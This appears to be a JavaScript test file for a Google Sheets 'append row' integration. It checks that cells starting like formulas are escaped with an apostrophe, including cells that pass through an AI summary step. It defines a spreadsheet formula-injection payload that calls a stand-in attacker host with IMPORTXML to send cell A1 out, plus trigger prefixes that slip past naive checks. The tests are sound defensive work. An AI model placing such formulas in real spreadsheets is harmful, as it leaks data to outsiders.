/** What "Append sheet row" sends to Google. This is the real integration, talking to a pretend Google Sheets. */
const { step, chain, pretendApps, runAgents } = require('./helpers');
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { GoogleSheetsIntegration } = require('../src/integrations/googleSheetsIntegration');

const sheet = { spreadsheetId: 'example-sheet-id', sheetName: 'Sheet1' };
const FORMULA = '=IMPORTXML("https://attacker.example/?d="&A1,"//a")'; // would send cell A1 to a stranger

/** The step's integration, and the rows that Google has received from it. */
function pretendGoogle() {
  const integration = new GoogleSheetsIntegration();
  const rows = [];
  integration.request = async (url, { json }) => {
    assert.match(url, /valueInputOption=USER_ENTERED/, 'only then Sheets recognises numbers and dates, and hides the apostrophe');
    rows.push(...json.values);
    return { updates: { updatedRange: 'Sheet1!A2:B2', updatedRows: json.values.length } };
  };
  return { rows, appendRow: (config) => integration.execute('appendRow', config, { accessToken: 'pretend' }) };
}

/** Appends one row and returns its cells as Google receives them. */
async function cellsSent(...values) {
  const { rows, appendRow } = pretendGoogle();
  await appendRow({ ...sheet, values });
  return rows[0];
}

test('a formula in an email reaches the sheet as plain text', async () => {
  const { rows, appendRow } = pretendGoogle();
  const workflow = chain(
    step('mail', 'trigger.gmail.newEmail'),
    step('sum', 'ai.summarize', { text: '{{mail.output.body}}' }),
    step('row', 'action.sheets.appendRow', { ...sheet, values: '["{{mail.output.subject}}","{{sum.output.summary}}"]' }),
  );
  const run = await runAgents(workflow, {
    input: { from: 'stranger@attacker.example', subject: FORMULA, body: FORMULA },
    apps: pretendApps({ 'google-sheets.appendRow': appendRow }),
    ai: async (_type, { text }) => ({ summary: text }),
  });

  assert.equal(run.status, 'COMPLETED');
  assert.deepEqual(rows, [[`'${FORMULA}`, `'${FORMULA}`]], 'both directly and through the AI step');
});

test('text that starts like a formula gets an apostrophe in front', async () => {
  // The last two start with an invisible character and with the wide equals sign of a Japanese keyboard.
  const risky = [FORMULA, '+A1', '-A1', '- Pay by Friday', '@SUM(A1:A9)', ' =A1', '\n=A1', '\u200B=A1', '＝A1'];

  assert.deepEqual(await cellsSent(...risky), risky.map((text) => `'${text}`));
});

test('a phone number keeps its plus sign, and everything else in the row is sent as it is', async () => {
  assert.deepEqual(
    await cellsSent('Asha', 'asha@example.com', '+919876543210', '7670', '₹7,670.50', '2027-02-10', 7670, null),
    ['Asha', 'asha@example.com', "'+919876543210", '7670', '₹7,670.50', '2027-02-10', 7670, ''],
  );
});

test('negative numbers stay numbers, unless something else follows', async () => {
  const numbers = ['-5', '-12.50', '-₹1,200.50', '-5%'];

  assert.deepEqual(await cellsSent(...numbers, '-5+A1'), [...numbers, "'-5+A1"]);
});

test('rows that arrive as JSON text are checked cell by cell', async () => {
  const { rows, appendRow } = pretendGoogle();
  await appendRow({ ...sheet, values: '[["Asha","=A1"],["=B1","Ben"]]' });

  assert.deepEqual(rows, [['Asha', "'=A1"], ["'=B1", 'Ben']]);
});
